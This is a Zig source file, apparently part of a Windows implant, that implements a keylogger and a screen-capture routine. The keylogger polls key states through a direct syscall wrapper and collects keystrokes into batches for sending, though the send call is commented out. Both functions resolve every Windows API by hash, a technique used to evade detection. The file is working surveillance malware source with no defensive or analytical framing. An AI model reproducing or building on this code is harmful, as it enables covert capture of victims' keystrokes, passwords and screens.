const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../resolver.zig");
const syscalls = @import("syscalls.zig");
const defs = @import("../definitions/definitions.zig");
const dbg = common.dbg;

pub fn startKeylogger(allocator: std.mem.Allocator, duration_secs: u32) !void {
    var buffer = std.ArrayList(u8).empty;
    defer buffer.deinit(allocator);

    const pGetTickCount64: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return error.MissingAPI);

    const start_tick = pGetTickCount64();
    const duration_ms = @as(u64, duration_secs) * 1000;

    var last_state = [_]usize{0} ** 256;

    while (pGetTickCount64() - start_tick < duration_ms) {
        var i: i32 = 8; // Skip mouse buttons
        while (i < 256) : (i += 1) {
            const state = syscalls.NtUserGetAsyncKeyState(i);
            const is_pressed = (state & 0x8000) != 0;

            if (is_pressed and last_state[@as(usize, @intCast(i))] == 0) {
                // Key just pressed
                try buffer.append(allocator, @as(u8, @intCast(i))); // Simplistic mapping for PoC
                dbg("Key pressed: {d}", .{i});
            }
            last_state[@as(usize, @intCast(i))] = if (is_pressed) 1 else 0;
        }

        if (buffer.items.len >= 50) {
            dbg("Batch reached. Sending {d} keys.", .{buffer.items.len});
            // network.send(buffer.items);
            buffer.clearRetainingCapacity();
        }

        // Sleep to prevent high CPU
        const pSleep: defs.KERNEL32.SLEEP = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_SLEEP) orelse return error.MissingAPI);
        pSleep(10);
    }
}

pub fn takeScreenshot() !void {
    dbg("Initiating Screen Capture...", .{});

    // 1. Resolve APIs
    const hUser32 = defs.HASHES.H_USER32;
    const hGdi32 = defs.HASHES.H_GDI32;
    const hKernel32 = defs.HASHES.H_KERNEL32;

    const pGetDesktopWindow: defs.USER32.GET_DESKTOP_WINDOW = @ptrCast(resolver.resolveAPI(hUser32, defs.HASHES.H_GETDESKTOPWINDOW) orelse { dbg("Failed to resolve GetDesktopWindow", .{}); return error.MissingAPI; });
    const pGetWindowDC: defs.USER32.GET_WINDOW_DC = @ptrCast(resolver.resolveAPI(hUser32, defs.HASHES.H_GETWINDOWDC) orelse { dbg("Failed to resolve GetWindowDC", .{}); return error.MissingAPI; });
    const pGetSystemMetrics: defs.USER32.GET_SYSTEM_METRICS = @ptrCast(resolver.resolveAPI(hUser32, defs.HASHES.H_GETSYSTEMMETRICS) orelse { dbg("Failed to resolve GetSystemMetrics", .{}); return error.MissingAPI; });
    const pReleaseDC: defs.USER32.RELEASE_DC = @ptrCast(resolver.resolveAPI(hUser32, defs.HASHES.H_RELEASEDC) orelse { dbg("Failed to resolve ReleaseDC", .{}); return error.MissingAPI; });

    const pCreateCompatibleDC: defs.GDI32.CREATE_COMPATIBLE_DC = @ptrCast(resolver.resolveAPI(hGdi32, defs.HASHES.H_CREATECOMPATIBLEDC) orelse { dbg("Failed to resolve CreateCompatibleDC", .{}); return error.MissingAPI; });
    const pCreateCompatibleBitmap: defs.GDI32.CREATE_COMPATIBLE_BITMAP = @ptrCast(resolver.resolveAPI(hGdi32, defs.HASHES.H_CREATECOMPATIBLEBITMAP) orelse { dbg("Failed to resolve CreateCompatibleBitmap", .{}); return error.MissingAPI; });
    const pSelectObject: defs.GDI32.SELECT_OBJECT = @ptrCast(resolver.resolveAPI(hGdi32, defs.HASHES.H_SELECTOBJECT) orelse { dbg("Failed to resolve SelectObject", .{}); return error.MissingAPI; });
    const pBitBlt: defs.GDI32.BIT_BLT = @ptrCast(resolver.resolveAPI(hGdi32, defs.HASHES.H_BITBLT) orelse { dbg("Failed to resolve BitBlt", .{}); return error.MissingAPI; });
    const pGetDIBits: defs.GDI32.GET_DIBITS = @ptrCast(resolver.resolveAPI(hGdi32, defs.HASHES.H_GETDIBITS) orelse { dbg("Failed to resolve GetDIBits", .{}); return error.MissingAPI; });
    const pDeleteDC: defs.GDI32.DELETE_DC = @ptrCast(resolver.resolveAPI(hGdi32, defs.HASHES.H_DELETEDC) orelse { dbg("Failed to resolve DeleteDC", .{}); return error.MissingAPI; });
    const pDeleteObject: defs.GDI32.DELETE_OBJECT = @ptrCast(resolver.resolveAPI(hGdi32, defs.HASHES.H_DELETEOBJECT) orelse { dbg("Failed to resolve DeleteObject", .{}); return error.MissingAPI; });

    const pCreateFileW: defs.KERNEL32.CREATE_FILE = @ptrCast(resolver.resolveAPI(hKernel32, defs.HASHES.H_CREATEFILEW) orelse { dbg("Failed to resolve CreateFileW", .{}); return error.MissingAPI; });
    const pWriteFile: defs.KERNEL32.WRITE_FILE = @ptrCast(resolver.resolveAPI(hKernel32, defs.HASHES.H_WRITEFILE) orelse { dbg("Failed to resolve WriteFile", .{}); return error.MissingAPI; });
    const pCloseHandle: defs.KERNEL32.C_HANDLE = @ptrCast(resolver.resolveAPI(hKernel32, defs.HASHES.H_CLOSEHANDLE) orelse { dbg("Failed to resolve CloseHandle", .{}); return error.MissingAPI; });
    const pHeapAlloc: defs.KERNEL32.H_ALLOC = @ptrCast(resolver.resolveAPI(hKernel32, defs.HASHES.H_HEAPALLOC) orelse { dbg("Failed to resolve HeapAlloc", .{}); return error.MissingAPI; });
    const pHeapFree: defs.KERNEL32.H_FREE = @ptrCast(resolver.resolveAPI(hKernel32, defs.HASHES.additiveHash("HeapFree")) orelse { dbg("Failed to resolve HeapFree", .{}); return error.MissingAPI; });
    const pGetProcessHeap: defs.KERNEL32.G_PROC_HEAP = @ptrCast(resolver.resolveAPI(hKernel32, defs.HASHES.additiveHash("GetProcessHeap")) orelse { dbg("Failed to resolve GetProcessHeap", .{}); return error.MissingAPI; });

    // 2. Capture Screen
    const hDesktop = pGetDesktopWindow();
    const hdcScreen = pGetWindowDC(hDesktop) orelse return error.CaptureFailed;
    defer _ = pReleaseDC(hDesktop, hdcScreen);

    const nWidth = pGetSystemMetrics(0); // SM_CXSCREEN
    const nHeight = pGetSystemMetrics(1); // SM_CYSCREEN

    const hdcMemDC = pCreateCompatibleDC(hdcScreen) orelse return error.CaptureFailed;
    defer _ = pDeleteDC(hdcMemDC);

    const hbmScreen = pCreateCompatibleBitmap(hdcScreen, nWidth, nHeight) orelse return error.CaptureFailed;
    defer _ = pDeleteObject(hbmScreen);

    _ = pSelectObject(hdcMemDC, hbmScreen);
    _ = pBitBlt(hdcMemDC, 0, 0, nWidth, nHeight, hdcScreen, 0, 0, defs.SRCCOPY);

    // 3. Prepare Bitmap Headers
    var bmi: defs.GDI32.BITMAPINFO = undefined;
    @memset(std.mem.asBytes(&bmi), 0);
    bmi.bmiHeader.biSize = @sizeOf(defs.GDI32.BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = nWidth;
    bmi.bmiHeader.biHeight = nHeight;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 24;
    bmi.bmiHeader.biCompression = defs.BI_RGB;

    const scanline_bits = nWidth * 24 + 31;
    const aligned_scanline = @divTrunc(scanline_bits, 32) * 4;
    const dwBmpSize = @as(usize, @intCast(aligned_scanline)) * @as(usize, @intCast(nHeight));

    const hHeap = pGetProcessHeap();
    const pPixels = pHeapAlloc(hHeap, 0, dwBmpSize) orelse return error.OutOfMemory;
    defer _ = pHeapFree(hHeap, 0, pPixels);

    _ = pGetDIBits(hdcMemDC, hbmScreen, 0, @intCast(nHeight), pPixels, &bmi, defs.DIB_RGB_COLORS);

    // Manually serialize BITMAPFILEHEADER (14 bytes) to avoid any struct padding issues
    var bfh_bytes: [14]u8 = undefined;
    bfh_bytes[0] = 'B';
    bfh_bytes[1] = 'M';

    const file_size = 54 + @as(u32, @intCast(dwBmpSize));
    std.mem.writeInt(u32, bfh_bytes[2..6], file_size, .little);

    bfh_bytes[6] = 0; // reserved1
    bfh_bytes[7] = 0;
    bfh_bytes[8] = 0; // reserved2
    bfh_bytes[9] = 0;

    std.mem.writeInt(u32, bfh_bytes[10..14], 54, .little); // bfOffBits

    // 4. Save to File
    const filename = std.unicode.utf8ToUtf16LeStringLiteral("screenshot.bmp");
    const hFile = pCreateFileW(filename, 0x40000000, 1, null, 2, 128, null); // GENERIC_WRITE, FILE_SHARE_READ, CREATE_ALWAYS
    if (@intFromPtr(hFile) == @as(usize, 0xFFFFFFFFFFFFFFFF)) return error.FileAccessDenied;
    defer _ = pCloseHandle(hFile);

    // Validate file size before writing
    const total_size: u32 = 14 + @sizeOf(defs.GDI32.BITMAPINFOHEADER) + @as(u32, @intCast(dwBmpSize));
    if (total_size > 10 * 1024 * 1024) return error.FileSizeExceeded; // Max 10MB screenshot

    if (pWriteFile(hFile, &bfh_bytes, 14, null, null) == 0) return error.FileWriteFailed;
    if (pWriteFile(hFile, &bmi.bmiHeader, @sizeOf(defs.GDI32.BITMAPINFOHEADER), null, null) == 0) return error.FileWriteFailed;
    if (pWriteFile(hFile, pPixels, @as(u32, @intCast(dwBmpSize)), null, null) == 0) return error.FileWriteFailed;

    dbg("Screen Capture saved to screenshot.bmp", .{});
}
